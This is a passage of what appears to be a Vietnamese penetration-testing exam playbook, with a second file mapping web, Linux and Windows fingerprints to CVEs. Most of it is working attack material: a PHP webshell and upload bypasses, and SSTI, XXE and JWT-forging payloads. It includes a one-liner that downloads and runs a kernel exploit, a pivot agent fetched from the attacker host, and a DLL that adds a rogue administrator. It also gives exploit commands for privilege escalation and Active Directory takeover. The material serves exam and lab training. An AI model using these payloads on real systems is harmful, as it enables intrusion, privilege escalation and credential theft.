  http-post-form "/login.php:username=^USER^&password=^PASS^:F=Invalid" -t 10 -f -V
```

**Dấu hiệu SQLi:** lỗi SQL, thay đổi status/length, login thành công với `admin' -- -`.
**Sau login admin:** tìm template editor, plugin upload, backup, diagnostics, command injection, file manager, export.

### 3.3 Nếu có upload

```bash
# Tạo webshell
cat > shell.php <<'EOF'
<?php system($_GET['cmd']); ?>
EOF
# Upload với Content-Type image/jpeg; thử tên: shell.php, shell.phtml, shell.phar, shell.php.jpg
curl -sk -F "file=@shell.php;type=image/jpeg;filename=shell.php" http://$IP/upload.php
# Truy cập
curl -sk "http://$IP/uploads/shell.php?cmd=id"
```

**Dấu hiệu:** response upload thành công, file xuất hiện ở `/uploads`, `/files`, `/images`, `/assets`.
**Bypass:** `Content-Type: image/jpeg`, `GIF89a;` + PHP, double extension, `.htaccess`, ZIP + zip-slip.

### 3.4 Nếu có fetch URL / SSRF

```bash
curl -sk "http://$IP/fetch?url=http://127.0.0.1:80/"
curl -sk "http://$IP/fetch?url=file:///etc/passwd"
curl -sk "http://$IP/fetch?url=http://localhost:8090/"
# Đọc JS tìm endpoint nội bộ
curl -sk http://$IP/static/app.js | grep -oE '/[a-zA-Z0-9_./?=&-]+' | sort -u
```

**Dấu hiệu:** response chứa nội dung trang nội bộ, `config/portal.ini`, `file:///etc/passwd`.
**Khai thác:** đọc config -> creds admin -> diagnostics/ping -> command injection (`127.0.0.1 | id`).

### 3.5 Nếu có template/SSTI

```text
{{7*7}}
{{config}}
${"freemarker.template.utility.Execute"?new()("id")}
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("id").read()}}{% endif %}{% endfor %}
```

**Dấu hiệu:** `49` thay vì `{{7*7}}`, lỗi template, output lệnh.
**Khai thác:** RCE -> reverse shell -> post-enum.

### 3.6 Nếu có XML upload

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root><data>&xxe;</data></root>
```

**Dấu hiệu:** response chứa nội dung file, lỗi parser XML.
**Khai thác:** đọc config, JWT key, `/etc/passwd` -> creds.

### 3.7 Nếu có JWT

```bash
# Decode header/payload
echo '<JWT>' | cut -d. -f1 | base64 -d 2>/dev/null
echo '<JWT>' | cut -d. -f2 | base64 -d 2>/dev/null
# Sửa role -> admin, ký lại nếu có key (từ XXE/LFI/config)
python3 -c 'import jwt; print(jwt.encode({"role":"admin","user":"admin"},"<KEY>",algorithm="HS256"))'
```

**Dấu hiệu:** cookie `auth_token` dạng 3 phần, payload có `role`.
**Khai thác:** sửa role, `alg:none`, crack key yếu.

### 3.8 Nếu có GraphQL

```json
{"query":"{__schema{types{name fields{name}}}}"}
{"query":"{__schema{mutationType{fields{name}}}}"}
```

**Dấu hiệu:** `/graphql` trả JSON, introspection bật, mutation ẩn (`hiddenRoleSync`).
**Khai thác:** mutation -> admin -> upload bypass -> RCE.

### 3.9 Nếu có S3 bucket

```bash
curl -s "https://BUCKET.s3.amazonaws.com/"
curl -s "https://BUCKET.s3.amazonaws.com/.env"
curl -s "https://BUCKET.s3.amazonaws.com/Notice.txt"
```

**Dấu hiệu:** XML listing, file `.env`, `Notice.txt`, credentials.
**Khai thác:** creds -> SSH/DB/internal.

### 3.10 Nếu có creds từ recon

```bash
nxc ssh $IP -u user -p pass
nxc smb $IP -u user -p pass
nxc winrm $IP -u user -p pass
nxc ftp $IP -u user -p pass
nxc mysql $IP -u user -p pass
ssh user@$IP
```

**Dấu hiệu:** `Pwn3d!`, shell, `id` thành công.
**Luôn thử lại creds trên mọi dịch vụ và mọi máy.**

## 4. Phase 3 - Linux post-enum & privesc (15-30 phút)

```bash
id; whoami; hostname; uname -a; cat /etc/os-release
sudo -l; sudo -V 2>/dev/null | head -3
find / -perm -4000 -type f 2>/dev/null
getcap -r / 2>/dev/null
cat /etc/crontab; ls -la /etc/cron.* /var/spool/cron/crontabs 2>/dev/null
ps aux; ss -tunap; ip a; ip route
cat /home/*/.bash_history 2>/dev/null
find / -maxdepth 4 \( -iname '*flag*' -o -iname 'local.txt' -o -iname 'proof.txt' \) 2>/dev/null
```

**Cây quyết định privesc:**

| Thấy | Làm gì |
|---|---|
| `sudo -l` NOPASSWD với tar/find/vim/nano/python/... | GTFOBins (mục 3 của `03_LINUX_PRIVESC.md`) |
| SUID bash/find/tar/vim/python/... | `bash -p`, `find . -exec /bin/sh -p \; -quit`, ... |
| Capabilities: `cap_setuid`, `cap_dac_override`, `cap_dac_read_search`, `cap_chown` | Python/gawk/tar exploit |
| Cron script writable / wildcard | Chèn lệnh, PATH hijack, tar wildcard |
| Kernel 2017-2026 | CopyFail -> DirtyFrag -> Fragnesia -> DirtyClone |
| Kernel 5.14-6.6 | CVE-2024-1086 |
| `sudo -V` 1.9.14-1.9.17 | CVE-2025-32463 `sudo-chwoot.sh` |
| `pkexec --version` <= 0.120 | PwnKit |
| Creds trong config/history/backup | `su`, `ssh`, `sudo -u` |
| NFS `no_root_squash` | SUID bash trên share |
| Docker/LXD group | Mount host / lxc privesc |
| `/etc/passwd` writable | Thêm user root |

**Kernel PoC nhanh:**

```bash
# CopyFail
curl -fsSL https://copy.fail/exp -o /tmp/copyfail.py && python3 /tmp/copyfail.py /usr/bin/su && su
# DirtyFrag
# git clone https://github.com/V4bel/dirtyfrag && cd dirtyfrag && gcc -O0 -Wall -o exp exp.c -lutil && ./exp
# Fragnesia
# python3 /home/kali/OnThi_2026/PoC/CVE-2026-46300/CVE-2026-46300.py
# DirtyClone
# gcc -O2 -o /tmp/dc /home/kali/OnThi_2026/PoC/CVE-2026-43503/CVE-2026-43503.c && /tmp/dc
# CVE-2024-1086
# git clone https://github.com/Notselwyn/CVE-2024-1086 && cd CVE-2024-1086 && make && ./exploit
# sudo chroot
# /home/kali/OnThi_2026/PoC/CVE-2025-32463-sudo-chwoot/sudo-chwoot.sh
```

**Sau khi root:** `cat /root/proof.txt`, `id`, `hostname`, `ip a` -> chụp ảnh.

## 5. Phase 4 - Root recon & pivot 1 (10-15 phút)

```bash
ip a; ip route; cat /etc/hosts; cat /etc/resolv.conf
cat /proc/net/arp; ss -tunap
find / -name 'id_rsa' -o -name 'id_ed25519' -o -name '*.kdbx' -o -name '*.env' 2>/dev/null
grep -RInE 'pass(word)?|secret|token|api[_-]?key' /opt /var/www /home /etc 2>/dev/null | head -100
```

**Dấu hiệu có subnet mới:** `ip route` có route không phải default, `ip a` có NIC thứ 2, ARP có host lạ.

**Dựng Ligolo (khuyến nghị):**

```bash
# Kali
source /home/kali/OnThi_2026/env.sh
sudo ip tuntap add user kali mode tun ligolo 2>/dev/null || true
sudo ip link set ligolo up
ligolo-proxy -selfcert -laddr 0.0.0.0:11601

# Pivot (Linux)
wget http://<KALI>:8000/agent-linux -O /tmp/agent && chmod +x /tmp/agent
/tmp/agent -connect <KALI>:11601 -ignore-cert -retry &

# Trong Ligolo: session -> 1 -> ifconfig -> start
sudo ip route add 10.10.10.0/24 dev ligolo
```

**Nếu không dùng Ligolo:** xem `14_TUNNEL_SSH_VA_AD.md` (SSH -D, Chisel, sshuttle, socat).

**Scan nội bộ:**

```bash
nmap -sn 10.10.10.0/24 -oG notes/internal_hosts.txt
nmap -Pn -n -p- --min-rate 3000 -T4 10.10.10.20 -oA notes/int_10.10.10.20
```

## 6. Phase 5 - Internal Linux 2/3 (30-45 phút/máy)

Lặp lại Phase 1-4 cho từng máy nội bộ. Tập trung thêm:

```bash
# Tìm creds Windows/AD
grep -RInE 'domain|pass|user|smb|ldap' /etc /opt /var/www /home 2>/dev/null | head -100
find / -iname '*.kdbx' -o -iname '*.rdp' -o -iname '*vnc*' -o -iname '*unattend*' 2>/dev/null
cat /etc/krb5.conf /etc/samba/smb.conf 2>/dev/null
hostname -f; realm list 2>/dev/null; klist 2>/dev/null
```

**Dấu hiệu máy domain-joined:** `/etc/krb5.conf`, `realm list` có domain, `hostname -f` có domain, SMB shares có `sysvol`, DNS trỏ DC.
**Nếu có `/etc/krb5.keytab`:** có thể dùng keytab để lấy ccache; dùng `kinit`/`impacket` hoặc copy keytab.

## 7. Phase 6 - Windows workstation (45-60 phút)

### 7.1 Truy cập

```bash
# Qua tunnel/proxychains nếu cần
nxc winrm <WIN_IP> -u <USER> -p <PASS>
nxc rdp <WIN_IP> -u <USER> -p <PASS>
evil-winrm -i <WIN_IP> -u <USER> -p <PASS>
evil-winrm -i <WIN_IP> -u <USER> -H <NTHASH>
xfreerdp3 /v:<WIN_IP> /u:<USER> /p:<PASS> /cert:ignore +clipboard
```

### 7.2 Enum

```cmd
whoami /all
hostname
systeminfo
wmic os get caption,version,buildnumber
ipconfig /all
net user
net localgroup administrators
cmdkey /list
sc query type= service state= all
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
dir C:\Users /s /b *local* *proof* *flag* *key* 2>nul
```

```powershell
powershell -ep bypass -nop
Get-CimInstance Win32_Service | Select Name,State,StartMode,StartName,PathName
Get-ScheduledTask | Select TaskName,TaskPath,State,Author
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue | Select FullName
Get-Content (Get-PSReadlineOption).HistorySavePath -ErrorAction SilentlyContinue
```

### 7.3 Cây quyết định privesc Windows

| Thấy | Làm gì |
|---|---|
| `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` | GodPotato/PrintSpoofer/SigmaPotato -> SYSTEM |
| Service unquoted path | Ghi exe vào thư mục cha, restart service |
| Service ACL yếu (`accesschk`) | `sc config binPath=...`, restart |
| Binary/folder ACL yếu (`icacls`) | Thay binary, restart |
| DLL thiếu/writable dir | DLL hijack: compile DLL, đặt đúng chỗ, restart |
| `AlwaysInstallElevated=1` | msfvenom msi -> msiexec |
| Scheduled task writable | Sửa script/exe |
| Creds trong `unattend.xml`, PS history, config | `runas`/evil-winrm/psexec |
| Build Windows 10/11 mới | RoguePlanet, Dark Elevator, TrustedHive, afd.sys |
| Build Server 2019/2022/2025 | CLFS, ALPC, DWM, ... |

### 7.4 DLL hijacking step-by-step

1. Tìm service/app chạy SYSTEM/Admin và thư mục writable:
   ```cmd
   sc qc <SVC>
   icacls "C:\Program Files\<App>"
   ```
2. Tìm DLL thiếu: `procmon` filter `Result is NAME NOT FOUND`, `Path ends with .dll`; hoặc `winPEAS`, `Seatbelt`, `DLLHijackHunter`.
3. Xem export DLL gốc (nếu cần): `x86_64-w64-mingw32-objdump -p original.dll | grep -A30 "Export Table"`.
4. Compile DLL:
   ```bash
   cat > evil.c <<'EOF'
   #include <windows.h>
   BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID p) {
     if (r == DLL_PROCESS_ATTACH) WinExec("cmd.exe /c net user pwn P@ssw0rd /add & net localgroup administrators pwn /add", 0);
     return TRUE;
   }
   EOF
   x86_64-w64-mingw32-gcc -shared -o evil.dll evil.c -lws2_32
   ```
5. Upload DLL vào thư mục service/app (qua evil-winrm `upload` hoặc `certutil`).
6. Restart service (`sc stop/start`, `Restart-Service`) hoặc trigger app.
7. Kiểm tra `net localgroup administrators` / shell SYSTEM.

## 8. Phase 7 - Pivot 2 & AD (60-90 phút)

### 8.1 Tunnel tới AD

```bash
# Ligolo session 2 (nếu AD subnet mới)
# Trên pivot 2: agent -> session 2 -> ifconfig -> start
sudo ip route add 10.10.20.0/24 dev ligolo

# Hoặc SSH chain (nếu có SSH)
ssh -D 1080 -N -f user@pivot1
ssh -o ProxyCommand="ssh -W %h:%p user@pivot1" -D 1081 -N -f user@pivot2
# proxychains: socks5 127.0.0.1 1080; socks5 127.0.0.1 1081
```

### 8.2 DNS + Kerberos

```bash
# Thêm DC vào hosts nếu cần
echo "<DC_IP> dc.<DOMAIN> <DOMAIN>" | sudo tee -a /etc/hosts
# Đồng bộ giờ
sudo ntpdate <DC_IP> 2>/dev/null || sudo rdate -n <DC_IP>
date -u
```

### 8.3 AD enum

```bash
nxc smb <DC> -u <USER> -p <PASS>
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol --trusted-for-delegation --admin-count
nxc smb <DC> -u <USER> -p <PASS> --shares
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
nxc ldap <DC> -u <USER> -p <PASS> -M adcs
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor
nxc smb <DC> -u <USER> -p <PASS> -M ntlm_reflection
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI>
```

### 8.4 Cây quyết định AD

| Thấy | Làm gì |
|---|---|
| `certipy find` báo ESC1 | Request cert với UPN admin -> `certipy auth` -> hash/TGT |
| `/certsrv/` mở, ESC8 | `ntlmrelayx --adcs --template DomainController` + coerce DC -> cert -> `certipy auth` -> DCSync |
| ESC17 (2026) | Request SAN theo hướng dẫn certipy/SpecterOps |
| Server 2025 + badsuccessor vulnerable | Tạo dMSA + link Administrator -> TGT -> DA |
| ADCS + unpatched 7/2026 | Certighost: `certighost.py` -> DC pfx -> `certipy auth` |
| LDAP signing bật + chưa patch 10/2026 | LDAP Switcheroo: `CVE-2026-70229.py` + coerce |
| SMB signing off + tạo được DNS | NTLM Reflection CVE-2025-33073 |
| Coerce được DC | Relay tới ADCS/SMB/LDAP tùy điều kiện |
| ACL: GenericAll/WriteDACL/ForceChangePassword | BloodHound -> `impacket-dacledit/owneredit/changepasswd` |
| RBCD (MAQ > 0) | `impacket-addcomputer` + `impacket-rbcd` + `getST` |
| Có DA/replication rights | `impacket-secretsdump -just-dc` |
| Kerberoast/AS-REP | Crack hash -> creds -> WinRM/RDP/DA |

### 8.5 Flag AD

```powershell
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue | Select FullName
type C:\Users\Administrator\Desktop\proof.txt
```

## 9. Phase 8 - Flags, bằng chứng, báo cáo

```bash
# Linux
whoami; id; hostname; ip a; cat /home/<user>/local.txt; cat /root/proof.txt
# Windows
whoami /all; hostname; ipconfig /all; type C:\Users\<user>\Desktop\local.txt; type C:\Users\Administrator\Desktop\proof.txt
```

- Lưu flag vào `flags/flags.txt`.
- Chụp ảnh theo thứ tự; ghi rõ đường dẫn.
- Điền báo cáo theo `00_CHIEN-LUOC-VA-BAO-CAO.md` / `Mau_Bao_Cao_Thi_2026.docx`.

## 10. Timebox & fallback

| Tình huống | Xử lý |
|---|---|
| Web không có CVE rõ | Kiểm tra backup/config/JS/S3; thử default creds; thử SQLi/LFI/upload |
| Brute quá 5 phút | Dừng, thử creds khác/default/credential reuse |
| Kernel PoC fail | Thử PoC khác; kiểm tra `uname -r`, userns; dùng misconfig |
| Windows không có SeImpersonate | Kiểm tra service/DLL/ACL/credentials/kernel |
| AD không có ADCS | BloodHound ACL, Kerberoast, RBCD, BadSuccessor, NTLM reflection |
| Không qua được pivot 2 | Dùng SSH chain/Chisel/socat; kiểm tra route/DNS/firewall |
| Hết thời gian 1 máy | Ghi chú, chuyển máy khác; quay lại sau |

## 11. Checklist cuối mỗi máy

- [ ] Flag user + flag root/SYSTEM.
- [ ] `ip a`/`ipconfig` đã lưu.
- [ ] Credentials đã thử lại trên mọi dịch vụ.
- [ ] Subnet mới đã scan.
- [ ] Screenshot đã chụp.
- [ ] Báo cáo đã ghi.


---
# FILE: 13_DAU-HIEU_NHAN-DIEN-CVE.md
---

# 13. DẤU HIỆU NHẬN DIỆN CVE / LỖ HỔNG

> Mục tiêu: từ một dấu hiệu quan sát được (header, version, path, lỗi, hành vi) -> xác định sản phẩm/phiên bản -> chọn CVE/lỗ hổng -> lệnh xác nhận -> lệnh khai thác.
> Nguyên tắc: **không kết luận CVE chỉ dựa vào 1 dấu hiệu**; phải xác nhận bằng version + hành vi + PoC.

## 1. Quy trình xác nhận CVE

1. **Nhận diện sản phẩm**: header, HTML, cookie, path, banner, lỗi.
2. **Xác định phiên bản**: header, `generator`, `/version`, `/about`, banner nmap, file JS/CSS, lỗi.
3. **Đối chiếu CVE**: `searchsploit`, `nuclei`, bảng bên dưới.
4. **Xác nhận**: chạy bước kiểm tra nhẹ (marker, version check, `--check`) trước khi khai thác.
5. **Khai thác**: chạy PoC; kiểm tra output/shell.
6. **Ghi lại**: command, output, screenshot.

## 2. Dấu hiệu Web: quan sát gì?

### 2.1 Header / response

```bash
curl -skI http://<IP>
curl -sk http://<IP> | head -100
```

| Header / giá trị | Gợi ý |
|---|---|
| `Server: Apache/2.4.x (Ubuntu)` | Linux + Apache; kiểm tra PHP, path traversal, CVE Apache |
| `Server: nginx/1.x` | Nginx; kiểm tra misconfig, alias, PHP-FPM |
| `Server: Microsoft-IIS/10.0` | IIS; ASP.NET, NemesIIS |
| `X-Powered-By: PHP/8.4.26` | PHP; PHP2Shell, PHP-CGI, LFI, upload |
| `X-Powered-By: ASP.NET` / `X-AspNet-Version` | ASP.NET; NemesIIS |
| `X-Powered-By: Express` | Node.js/Express |
| `X-Powered-By: Servlet/...` / `Server: Apache-Coyote/1.1` | Tomcat |
| `X-Jenkins: 2.x` | Jenkins |
| `X-Generator: WordPress 6.x` | WordPress |
| `Set-Cookie: PHPSESSID=` | PHP |
| `Set-Cookie: JSESSIONID=` | Java/Tomcat |
| `Set-Cookie: ASP.NET_SessionId=` | ASP.NET |
| `Set-Cookie: CraftSessionId=` | Craft CMS |
| `Set-Cookie: roundcube_sessid=` | Roundcube |
| `Set-Cookie: _gitlab_session=` | GitLab |
| `Set-Cookie: auth_token=` (JWT) | Ứng dụng custom/JWT |
| `WWW-Authenticate: Basic` | Basic auth; thử default creds |
| `WWW-Authenticate: NTLM` | Windows auth; có thể relay |

### 2.2 HTML / meta / static paths

| Dấu hiệu | Sản phẩm |
|---|---|
| `/wp-content/`, `/wp-includes/`, `wp-json` | WordPress |
| `/sites/default/files/`, `Drupal` | Drupal |
| `/administrator/`, `option=com_`, `/media/` | Joomla |
| `/_next/static/`, `__NEXT_DATA__`, `Next.js` | Next.js |
| `/static/app.js`, `Flask`, `Werkzeug` | Flask/Python |
| `Whitelabel Error Page` | Spring Boot |
| `Whoops`, `Laravel` | Laravel |
| `/actuator`, `/swagger-ui`, `/v2/api-docs` | Spring Boot |
| `/certsrv/` | ADCS Web Enrollment |
| `/manager/html`, `/host-manager` | Tomcat |
| `/script`, `/jnlpJars/jenkins-cli.jar` | Jenkins |
| `/users/sign_in`, `/api/v4/` | GitLab |
| `/_task=login`, `roundcube` | Roundcube |
| `/admin/login`, `Craft` | Craft CMS |
| `/login.do`, `ServiceNow` | ServiceNow |
| `/irj/portal`, `/developmentserver/` | SAP NetWeaver |
| `/WebInterface/`, `CrushFTP` | CrushFTP |
| `/login.html`, `TeamCity` | TeamCity |

### 2.3 Cookie / token

| Cookie | Ý nghĩa |
|---|---|
| `PHPSESSID` | PHP session; PHP2Shell, LFI |
| `JSESSIONID` | Java; Tomcat/Spring |
| `ASP.NET_SessionId` | ASP.NET |
| `CraftSessionId` | Craft CMS |
| `roundcube_sessid` | Roundcube |
| `_gitlab_session` | GitLab |
| `auth_token` / `jwt` | JWT; decode, sửa role |
| `session` (Flask) | Flask session; có thể đọc nếu có secret key |

### 2.4 Lỗi / hành vi

| Dấu hiệu | Gợi ý |
|---|---|
| Lỗi SQL (`You have an error in your SQL syntax`, `SQLSTATE`) | SQLi |
| Lỗi template (`TemplateSyntaxError`, `Freemarker`, `Twig`) | SSTI |
| Lỗi XML parser, `DOCTYPE` | XXE |
| `Invalid %-encoding` (GitLab) | CVE-2026-85706 |
| `NEMESIIS-RCE` / header `X-NemesIIS` | NemesIIS đã chạy |
| `Set-Cookie: PHPSESSID` lạ sau request OOM | PHP2Shell |
| Upload thành công nhưng file không thực thi | kiểm tra đường dẫn/extension/Content-Type |
| Redirect tới `/certsrv/` | ADCS Web Enrollment |
| Trang yêu cầu đăng nhập NTLM | relay/coercion |

## 3. Bảng CVE Web 2024-2026: dấu hiệu -> xác nhận -> khai thác

| CVE / tên | Dấu hiệu nhận diện | Lệnh xác nhận | Khai thác |
|---|---|---|---|
| **CVE-2026-109618/109619 PHP2Shell** | PHP 5.4-8.5.11; `session.upload_progress.enabled=On`; `PHPSESSID`; bất kỳ app PHP nào | `python3 poc_109618.py -u http://<IP>/index.php` | `python3 poc_109618.py -u http://<IP>/index.php -c 'id>px.php' --fetch /px.php` |
| **CVE-2026-142748 NemesIIS** | IIS + ASP.NET Framework 3.5/4.6.2-4.8.1; `X-AspNet-Version`; `.aspx` | `python3 poc.py --target http://<IP>` (marker) | `nemesiis_poc.py --target http://<IP> --cmd whoami`; `--interactive` |
| **CVE-2026-85706 GitLab** | GitLab CE/EE 18.7-19.3.1; `_gitlab_session`; có public project | `python3 exploit.py http://<IP> --check` | `python3 exploit.py http://<IP> --read /etc/passwd`; `--read .../gitlab-secrets.json` |
| **CVE-2025-55182 React2Shell** | Next.js App Router 14.3-16.0.6; React 19.0-19.2; `/_next/`; `Next-Action` | `python3 react2shell-poc.py -t http://<IP> --check` | `-c 'id'`; `--revshell --lhost ... --lport ...` |
| **CVE-2025-29927 Next.js** | Next.js < 12.3.5/13.5.9/14.2.25/15.2.3; middleware auth | `curl -H 'x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware' http://<IP>/admin` | Bypass -> admin -> upload/template RCE |
| **CVE-2025-24813 Tomcat** | Tomcat 9.0.0-9.0.98/10.1.0-10.1.34/11.0.0-11.0.2; `readonly=false`; PersistentManager | `curl -X PUT http://<IP>:8080/test.txt -d test` | `python3 exploit.py <url> <payload.ser> <session> <trigger>` |
| **CVE-2025-49113 Roundcube** | Roundcube <= 1.5.9/1.6.10; `roundcube_sessid`; cần creds | `curl -s http://<IP>/ | grep -i roundcube` | `python3 CVE-2025-49113.py <url> <user> <pass> <cmd>` |
| **CVE-2025-32432 Craft CMS** | Craft CMS <= 5.6.16; `CraftSessionId`; `/admin/login` | `python3 exploit.py -u http://<IP> -c 'id'` | `python3 exploit.py -u http://<IP> -c 'id'` |
| **CVE-2024-4577 PHP-CGI** | Windows + PHP CGI (XAMPP); PHP 8.1<8.1.29, 8.2<8.2.20, 8.3<8.3.8; locale CJK | `curl "http://<IP>/php-cgi/php-cgi.exe?%ADd+allow_url_include%3D1"` | `python3 watchTowr-vs-php_cve-2024-4577.py -c "<?php system('whoami');?>" -t http://<IP>/test.php` |
| **CVE-2024-23897 Jenkins** | Jenkins <= 2.441/LTS 2.426.2; `X-Jenkins`; `/jnlpJars/jenkins-cli.jar` | `java -jar jenkins-cli.jar -s http://<IP>:8080 -http help 1 "@/etc/passwd"` | Đọc `master.key`/`secret.key`/`initialAdminPassword` -> RCE |
| **CVE-2024-27198 TeamCity** | TeamCity <= 2023.11.3; `/login.html`; port 8111 | `python3 RCity.py -t http://<IP>:8111 -c id` | Tạo admin/RCE |
| **CVE-2024-4040 CrushFTP** | CrushFTP v10; `/WebInterface/` | `python3 CVE-2024-4040.py http://<IP>:8080 --valid_username crushadmin` | Auth bypass/file read/RCE |
| **CVE-2024-4879 ServiceNow** | ServiceNow; `/login.do`; `ServiceNow` | `nuclei -t servicenow.yaml -l targets.txt` | Jelly template injection -> RCE |
| **CVE-2025-31324 SAP** | SAP NetWeaver; port 50000; `/irj/portal` | `curl http://<IP>:50000/developmentserver/metadatauploader` | `python3 PoC.py --host ... --endpoint /developmentserver/metadatauploader --file shell.jsp` |
| **CVE-2024-37085 ESXi** | VMware ESXi; AD joined | Kiểm tra ESXi/AD | Tạo group `ESX Admins` + user -> admin ESXi |
| **CVE-2023-6553 Backup Migration** | WordPress plugin Backup Migration <= 1.3.7 | `wpscan --url ... -e ap` thấy plugin | LFI + php filter chain -> RCE |
| **CVE-2023-23752 Joomla** | Joomla 4.0-4.2.7 | `joomscan -u http://<IP>` | `/api/index.php/v1/config/application?public=true` -> creds |
| **CVE-2023-4911 Looney Tunables** | glibc 2.34-2.38 | `ldd --version` | PoC glibc tunables -> root |
| **CVE-2023-0386 OverlayFS** | Kernel < 6.2; overlayfs | `cat /proc/filesystems | grep overlay` | PoC overlayfs -> root |

## 4. Dấu hiệu Linux kernel / local LPE

```bash
uname -r; cat /proc/version; cat /etc/os-release
cat /proc/sys/kernel/unprivileged_userns_clone 2>/dev/null
unshare -Urn true && echo "userns OK"
sudo -V 2>/dev/null | head -3
pkexec --version 2>/dev/null
ldd --version | head -1
lsmod | grep -E 'nf_tables|esp4|esp6|rxrpc|overlay'
cat /proc/filesystems | grep overlay
```

| CVE / tên | Dấu hiệu / điều kiện | Xác nhận / khai thác |
|---|---|---|
| **CopyFail CVE-2026-31431** | Kernel 2017 -> patch 2026-04; hầu hết distro; AF_ALG | `python3 PoC/copy-fail-CVE-2026-31431/copy_fail_exp.py`; hoặc `PoC/copy-fail-c/exploit` |
| **DirtyFrag CVE-2026-43284/43500** | Kernel 2017/2023 -> 2026-05; xfrm-ESP/RxRPC; userns | `gcc -O0 -Wall -o exp exp.c -lutil && ./exp` (repo `V4bel/dirtyfrag`) |
| **Fragnesia CVE-2026-46300** | Kernel 2026-05; ESP-in-TCP; userns | `python3 PoC/CVE-2026-46300/CVE-2026-46300.py` hoặc `gcc -O2 -w fragnesia.c -o exp && ./exp; /usr/bin/su` |
| **DirtyClone CVE-2026-43503** | Kernel 2026-05; userns + netns | `gcc -O2 -o dc PoC/CVE-2026-43503/CVE-2026-43503.c && ./dc` |
| **pedit COW CVE-2026-46331** | Kernel 5.18-7.1-rc7; net/sched act_pedit; userns | `PoC/linux-lpe-2026/pocs/CVE-2026-46331-pedit-cow/` (`make; ./packet_edit_meme`; Ubuntu `--ubuntu`) |
| **ptrace CVE-2026-46333** | Kernel <=6.15; ptrace/pidfd_getfd | `PoC/linux-lpe-2026/pocs/CVE-2026-46333-ptrace/` |
| **CVE-2024-1086** | Kernel 5.14-6.6; `nf_tables`; userns | `cd PoC/CVE-2024-1086; make; ./exploit` |
| **CVE-2024-0582** | Kernel 6.4-6.7.1; io_uring | repo `ysanatomic/io_uring_LPE-CVE-2024-0582` |
| **CVE-2025-32463** | `sudo -V` 1.9.14-1.9.17 | `PoC/CVE-2025-32463-sudo-chwoot/sudo-chwoot.sh` |
| **CVE-2023-4911** | glibc 2.34-2.38 | PoC Looney Tunables |
| **CVE-2023-0386** | Kernel < 6.2; overlayfs; userns | PoC overlayfs |
| **CVE-2023-32233** | Kernel 5.1-6.3.1; nf_tables | PoC nf_tables |
| **PwnKit CVE-2021-4034** | `pkexec --version` <= 0.120 | `PwnKit` / `PwnKit32` |
| **DirtyPipe CVE-2022-0847** | Kernel 5.8-5.16.10 | `exploit-1` |

**Lưu ý:** với CopyFail/DirtyFrag/Fragnesia/DirtyClone, không reboot; kiểm tra `unshare -Urn true`; sau khi root có thể `echo 3 > /proc/sys/vm/drop_caches`.

## 5. Dấu hiệu Windows service / DLL / token

```cmd
whoami /all
whoami /priv
sc qc <SERVICE>
sc query type= service state= all
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\"
icacls "C:\Program Files"
accesschk.exe -uwcqv "Everyone" *
accesschk.exe -uwcqv "Users" *
reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

| Dấu hiệu | Kết luận | Khai thác |
|---|---|---|
| `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` | Token impersonation | GodPotato/PrintSpoofer/SigmaPotato -> SYSTEM |
| `SeBackupPrivilege` | Đọc SAM/SYSTEM/NTDS | `reg save`, `diskshadow`, `robocopy /B` |
| `SeTakeOwnershipPrivilege` | Chiếm file | `takeown`, `icacls` |
| `SeDebugPrivilege` | Dump LSASS | procdump, mimikatz |
| Service `PathName` không quote + có space | Unquoted service path | Ghi exe vào thư mục cha, restart |
| `accesschk` báo `SERVICE_CHANGE_CONFIG` | Weak service ACL | `sc config binPath=...` |
| `icacls` báo `(M)`/`(F)` cho user | Weak binary/folder | Thay binary, restart |
| Service thiếu DLL / thư mục writable | DLL hijacking | Compile DLL, đặt đúng chỗ, restart |
| `AlwaysInstallElevated=1` | MSI privesc | `msfvenom -f msi`, `msiexec` |
| Scheduled task script writable | Task hijack | Sửa script/exe |
| `unattend.xml`, PS history, config có creds | Credential leak | `runas`, evil-winrm, psexec |

## 6. Dấu hiệu Windows kernel CVE

```cmd
wmic os get caption,version,buildnumber
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
cmd /c ver
```

| CVE / tên | Dấu hiệu / phiên bản | Khai thác |
|---|---|---|
| **RoguePlanet CVE-2026-50656** | Win10/11 (không Server); Defender bật | `RoguePlanet.exe` (repo `MSNightmare/RoguePlanet`) |
| **Dark Elevator CVE-2026-50343** | Win11 25H2; `InstallService` registry writable | `exploit.ps1 -PayloadDll ...`; hoặc `isrun.exe shell` |
| **TrustedHive CVE-2026-81963** | Win11 23H2-26H1/Server 2025; CBS COM | `TrustedHive_PoC.exe`; hoặc `dpx_watcher.exe` + `dpx_client.exe` |
| **CVE-2026-68820 afd.sys** | Win10/11/Server; build < 2026-08 | PoC afd.sys |
| **CVE-2026-85880 ALPC** | Win10 1809+/Server 2019+; build < 2026-09 | PoC ALPC |
| **CVE-2026-21519 DWM** | Win10/11 | PoC DWM |
| **CVE-2026-33824 IKEEXT** | Windows IKEEXT; port 500/4500 | PoC remote |
| **CVE-2025-29824 CLFS** | Win10/11; build < 2025-04 | `PoC/CVE-2025-29824/win10_poc` / `win11_poc` |
